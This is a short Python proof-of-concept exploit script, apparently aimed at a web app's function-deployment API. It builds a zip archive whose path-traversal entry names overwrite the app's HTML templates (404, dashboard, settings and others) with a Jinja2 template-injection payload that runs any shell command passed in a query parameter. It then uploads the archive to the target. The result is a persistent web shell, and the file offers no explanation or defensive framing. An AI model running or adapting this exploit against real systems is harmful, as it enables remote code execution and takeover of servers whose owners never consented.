import io, sys, zipfile, requests

if len(sys.argv) < 2:
    raise SystemExit("usage: python poc.py <base_url>")

HOST = sys.argv[1].rstrip("/")
payload = '{{ config.__class__.__init__.__globals__["os"].popen(request.args.get("c","")).read() }}SSTE1NF'

buf = io.BytesIO()
with zipfile.ZipFile(buf, "w") as z:
    for name in ["404.html", "releases.html", "dashboard.html",
                 "functions.html", "new_function.html", "settings.html"]:
        z.writestr("../../templates/" + name, payload)

requests.post(
    HOST + "/api/v1/functions/deploy",
    data={"name": "zzrepair"},
    files={"package": ("tpl.zip", buf.getvalue())},
)
